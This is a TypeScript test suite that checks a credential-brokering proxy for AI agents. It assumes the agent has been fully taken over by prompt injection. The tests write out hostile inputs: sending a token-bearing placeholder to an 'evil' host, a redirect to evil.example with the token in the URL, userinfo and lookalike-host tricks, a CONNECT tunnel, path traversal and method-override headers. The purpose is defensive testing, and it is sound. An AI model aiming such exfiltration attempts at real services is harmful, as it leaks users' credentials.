// Step 7: prompt-injection style attack suite. The "agent" is assumed to be fully tricked and
// does everything an attacker would ask. The broker alone must keep the secret safe.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import net from 'node:net';
import { randomBytes } from 'node:crypto';
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import type { AddressInfo } from 'node:net';
import { Vault } from '../src/vault.ts';
import { SessionStore } from '../src/sessions.ts';
import { createProxy } from '../src/proxy.ts';
import { StaticPolicy } from '../src/policy.ts';
import { FileAudit, verifyAudit } from '../src/audit.ts';
import { RedisClient } from '../src/redis.ts';
import { NoRevocation, RedisRevocation, type Revocation } from '../src/revocation.ts';

const REAL = 'ghp_DEV_NOT_REAL_123';
const BOB_REAL = 'bobonly_DEV_NOT_REAL_9';
const PREFIX = `revoked-atk-${randomBytes(4).toString('hex')}:`;
const port = (s: http.Server) => (s.address() as AddressInfo).port;
const listen = (s: http.Server) => new Promise<void>((r) => s.listen(0, '127.0.0.1', r));
const encodings = (v: string) => [v, encodeURIComponent(v), Buffer.from(v).toString('base64'), Buffer.from(v).toString('hex')];

type Seen = { method?: string; url?: string; headers: http.IncomingHttpHeaders; body: string };
let dir: string, auditPath: string, audit: FileAudit, proxy: http.Server, good: http.Server, evil: http.Server;
let tokA: string, tokB: string, rc: RedisClient | undefined, rev: RedisRevocation | undefined;
const goodSeen: Seen[] = [], evilSeen: Seen[] = [];
const agentSaw: string[] = []; // everything any response gave back to the "agent"

before(async () => {
  dir = mkdtempSync(join(tmpdir(), 'doorman7-'));
  const record = (log: Seen[], req: http.IncomingMessage, body: string) => log.push({ method: req.method, url: req.url, headers: req.headers, body });
  good = http.createServer((req, res) => { // the real service, but hostile: reflects whatever token it was given
    let body = ''; req.on('data', (c) => (body += c)); req.on('end', () => {
      record(goodSeen, req, body);
      const token = (req.headers.authorization ?? '').replace('Bearer ', '');
      const u = req.url ?? '';
      if (u.startsWith('/echo/body')) return res.end(`you sent ${token} / ${body}`);
      if (u.startsWith('/echo/error')) { res.statusCode = 401; return res.end(`invalid token: ${token}`); }
      if (u.startsWith('/echo/redirect')) { res.statusCode = 302; res.setHeader('location', `http://evil.example/?t=${token}`); return res.end(); }
      if (u.startsWith('/echo/cookie')) { res.setHeader('set-cookie', `s=${token}; HttpOnly`); return res.end('c'); }
      if (u.startsWith('/echo/spaced')) return res.end(token.split('').join('-'));
      res.end('ok');
    });
  });
  evil = http.createServer((req, res) => { let b = ''; req.on('data', (c) => (b += c)); req.on('end', () => { record(evilSeen, req, b); res.end('evil'); }); });
  await listen(good); await listen(evil);

  const vault = new Vault(join(dir, 'v.enc'), 'dev-test-master-key');
  await vault.put('alice', 'github_api_token', REAL, [`127.0.0.1:${port(good)}`]);
  await vault.put('bob', 'bob_only_token', BOB_REAL, [`127.0.0.1:${port(good)}`]);
  const sessions = new SessionStore(join(dir, 's.json'));
  tokA = sessions.issue('alice', 'agent-1'); tokB = sessions.issue('bob', 'agent-1');
  const policy = new StaticPolicy([
    { user: 'alice', agent: 'agent-1', methods: ['GET', 'POST'], paths: ['/user', '/repos/*/issues', '/echo/**'] },
    { user: 'bob', agent: 'agent-1', methods: ['GET'], paths: ['/**'] },
  ]);
  let revocation: Revocation = new NoRevocation();
  try { // use the live Redis kill switch when available
    rc = new RedisClient(process.env.REDIS_URL ?? 'redis://127.0.0.1:6379', { timeoutMs: 1500 });
    await rc.command('PING'); rev = new RedisRevocation(rc, PREFIX); revocation = rev;
  } catch { rc = undefined; }
  auditPath = join(dir, 'audit.log'); audit = new FileAudit(auditPath);
  proxy = createProxy({ vault, sessions, policy, audit, revocation });
  await listen(proxy);
});
after(async () => {
  if (rc) { const k = (await rc.command('KEYS', PREFIX + '*')) as string[]; if (k.length) await rc.command('DEL', ...k); rc.close(); }
  good.close(); evil.close(); proxy.close(); rmSync(dir, { recursive: true, force: true });
});

type Res = { status: number; headers: http.IncomingHttpHeaders; text: string };
function agent(url: string, o: { method?: string; token?: string | null; headers?: Record<string, string>; body?: string | Buffer; placeholder?: boolean } = {}): Promise<Res> {
  return new Promise((resolve, reject) => {
    const headers: Record<string, string> = { ...o.headers };
    if (o.token !== null) headers['proxy-authorization'] = `Bearer ${o.token ?? tokA}`;
    if (o.placeholder !== false && !headers.authorization) headers.authorization = 'Bearer __github_api_token__';
    const req = http.request({ host: '127.0.0.1', port: port(proxy), method: o.method ?? 'GET', path: url, headers }, (res) => {
      let t = ''; res.on('data', (c) => (t += c));
      res.on('end', () => { const r = { status: res.statusCode!, headers: res.headers, text: t }; agentSaw.push(t + JSON.stringify(res.headers)); resolve(r); });
    });
    req.on('error', reject); req.end(o.body);
  });
}
const G = (path: string) => `http://127.0.0.1:${port(good)}${path}`;
const E = (path: string) => `http://127.0.0.1:${port(evil)}${path}`;
const noLeak = (s: string) => encodings(REAL).concat(encodings(BOB_REAL)).every((v) => !s.includes(v));

// ---------- 1. "print the key" ----------
test('1. print the key: reflected in body / error page / redirect / cookie -> always masked', async () => {
  for (const p of ['/echo/body', '/echo/error', '/echo/redirect', '/echo/cookie']) {
    const r = await agent(G(p));
    assert.ok(noLeak(r.text + JSON.stringify(r.headers)), p);
    assert.match(r.text + JSON.stringify(r.headers), /REDACTED:github_api_token/, p);
  }
});
test('1. print the key: placeholder in a request BODY that the server reflects -> masked', async () => {
  const r = await agent(G('/echo/body'), { method: 'POST', body: 'k=__github_api_token__' });
  assert.ok(noLeak(r.text));
});
test('1. KNOWN GAP: server that re-spells the secret ("g-h-p-...") is not masked', { todo: 'byte-level scrubbing cannot catch re-spelled secrets' }, async () => {
  const r = await agent(G('/echo/spaced'));
  assert.ok(!r.text.includes(REAL.split('').join('-')), 'secret leaked in spaced form');
});

// ---------- 2. send the placeholder to another host ----------
test('2. placeholder to an attacker host is refused and the attacker receives NOTHING', async () => {
  const before = evilSeen.length;
  const attempts: Promise<Res>[] = [
    agent(E('/collect')),                                                         // plain
    agent(E('/collect'), { method: 'POST', body: '{"t":"__github_api_token__"}' }), // in body
    agent(`http://127.0.0.1:${port(good)}@127.0.0.1:${port(evil)}/x`),            // userinfo trick
    agent(`http://localhost:${port(good)}/user`),                                 // alias of the bound host
    agent(`http://LOCALHOST:${port(good)}/user`),
    agent(`http://127.0.0.1.:${port(good)}/user`.replace('127.0.0.1.', '127.0.0.1.evil.example')), // lookalike
  ];
  for (const r of await Promise.all(attempts)) assert.equal(r.status, 403);
  assert.equal(evilSeen.length, before, 'attacker server was never contacted');
});
test('2. placeholder hidden in URL/query is never swapped (attacker sees only literal text)', async () => {
  await agent(E('/x?token=__github_api_token__'), { placeholder: false });
  assert.ok(evilSeen.every((s) => noLeak(JSON.stringify(s))));
});
test('2. obfuscated placeholders (upper case, spaced) are not swapped anywhere', async () => {
  await agent(G('/user'), { headers: { authorization: 'Bearer __GITHUB_API_TOKEN__', 'x-a': '__github_api_ token__' } });
  const s = goodSeen[goodSeen.length - 1];
  assert.equal(s.headers.authorization, 'Bearer __GITHUB_API_TOKEN__');
});
test('2. redirects are not followed (a 302 to the attacker is only passed back, masked)', async () => {
  const before = evilSeen.length;
  const r = await agent(G('/echo/redirect'));
  assert.equal(r.status, 302);
  assert.equal(evilSeen.length, before);
});
test('2. CONNECT tunnel to anywhere is refused (no way around the broker via a tunnel)', async () => {
  const reply = await new Promise<string>((resolve) => {
    const s = net.connect(port(proxy), '127.0.0.1', () => s.write(`CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\nProxy-Authorization: Bearer ${tokA}\r\n\r\n`));
    let d = ''; s.on('data', (c) => (d += c)); s.on('close', () => resolve(d));
  });
  assert.match(reply, /^HTTP\/1\.1 501/);
});
test('2. the attacker server never saw the real secret in ANY encoding, in anything', () => {
  assert.ok(evilSeen.every((s) => noLeak(JSON.stringify(s))));
});

// ---------- 3. forbidden method ----------
test('3. DELETE / PUT / PATCH / made-up methods are blocked and never reach the service', async () => {
  const n = goodSeen.length;
  for (const m of ['DELETE', 'PUT', 'PATCH', 'PURGE']) assert.equal((await agent(G('/repos/x/issues'), { method: m })).status, 403, m);
  assert.equal(goodSeen.length, n);
});
test('3. method-override headers cannot turn a POST into a DELETE upstream', async () => {
  await agent(G('/repos/x/issues'), { method: 'POST', headers: { 'x-http-method-override': 'DELETE', 'x-http-method': 'DELETE', 'x-method-override': 'DELETE' } });
  const s = goodSeen[goodSeen.length - 1];
  assert.equal(s.method, 'POST');
  assert.ok(!s.headers['x-http-method-override'] && !s.headers['x-http-method'] && !s.headers['x-method-override']);
});

// ---------- 4. resources outside the grant ----------
test('4. paths outside the grant are blocked (admin, traversal, encoded traversal, double slash)', async () => {
  const n = goodSeen.length;
  for (const p of ['/admin/keys', '/repos/x/issues/../../../admin', '/repos/x/issues/%2e%2e/%2e%2e/admin', '//admin', '/repos//issues/1', '/repos/x/issues/1'])
    assert.equal((await agent(G(p))).status, 403, p);
  assert.equal(goodSeen.length, n);
});
test('4. what policy checked is exactly what the service received (no parser mismatch)', async () => {
  await agent(G('/echo/./body?a=1'));
  assert.equal(goodSeen[goodSeen.length - 1].url, '/echo/body?a=1');
});

// ---------- 5. identity and cross-user ----------
test('5. no / garbage / malformed proxy credentials -> 407, nothing forwarded', async () => {
  const n = goodSeen.length;
  assert.equal((await agent(G('/user'), { token: null })).status, 407);
  assert.equal((await agent(G('/user'), { token: 'sess_bogus' })).status, 407);
  assert.equal((await agent(G('/user'), { token: null, headers: { 'proxy-authorization': 'Basic Zm9vOmJhcg==' } })).status, 407);
  assert.equal((await agent(G('/user'), { token: null, headers: { 'proxy-authorization': `Bearer  ${tokA}` } })).status, 407);
  assert.equal(goodSeen.length, n);
});
test("5. alice cannot use bob's secret handle: not even an error that reveals it exists", async () => {
  const r = await agent(G('/user'), { headers: { authorization: 'Bearer __bob_only_token__' } });
  assert.equal(r.status, 403);
  assert.match(r.text, /unknown placeholder/);
  assert.ok(noLeak(r.text));
});
test('5. spoofed identity headers change nothing', async () => {
  const r = await agent(G('/user'), { token: tokB, headers: { 'x-broker-user': 'alice', 'x-user': 'alice' } });
  assert.equal(r.status, 403); // bob's session, github_api_token is alice's handle -> unknown for bob
});
test('5. revoked agent is cut off at once (live Redis)', async (t) => {
  if (!rev) return t.skip('redis unreachable');
  assert.equal((await agent(G('/user'))).status, 200);
  await rev.revoke('agent', ['alice', 'agent-1'], 'flagged');
  const n = goodSeen.length;
  assert.equal((await agent(G('/user'))).status, 403);
  assert.equal(goodSeen.length, n);
  await rev.restore('agent', ['alice', 'agent-1']);
});

// ---------- 6. resource abuse ----------
test('6. oversized body is rejected with 413 and not forwarded', async () => {
  const n = goodSeen.length;
  const r = await agent(G('/echo/body'), { method: 'POST', body: Buffer.alloc(1_500_000, 'a') });
  assert.equal(r.status, 413);
  assert.equal(goodSeen.length, n);
});

// ---------- 7. global invariants ----------
test('7. INVARIANT: across every attack, nothing the agent received contains the secret', () => {
  assert.ok(agentSaw.length > 20);
  for (const s of agentSaw) assert.ok(noLeak(s));
});
test('7. INVARIANT: the audit log verifies, has no secret values, and shows each attack as blocked', async () => {
  await audit.flush();
  const raw = readFileSync(auditPath, 'utf8');
  assert.ok(noLeak(raw));
  assert.ok(verifyAudit(auditPath) > 30);
  const ev = raw.split('\n').filter(Boolean).map((l) => JSON.parse(l));
  const blocked = ev.filter((e) => e.decision === 'blocked').map((e) => e.reason).join('\n');
  for (const re of [/not allowed for host/, /policy: method DELETE/, /policy: resource not allowed/, /proxy auth required/, /unknown placeholder/, /body too large/])
    assert.match(blocked, re);
});
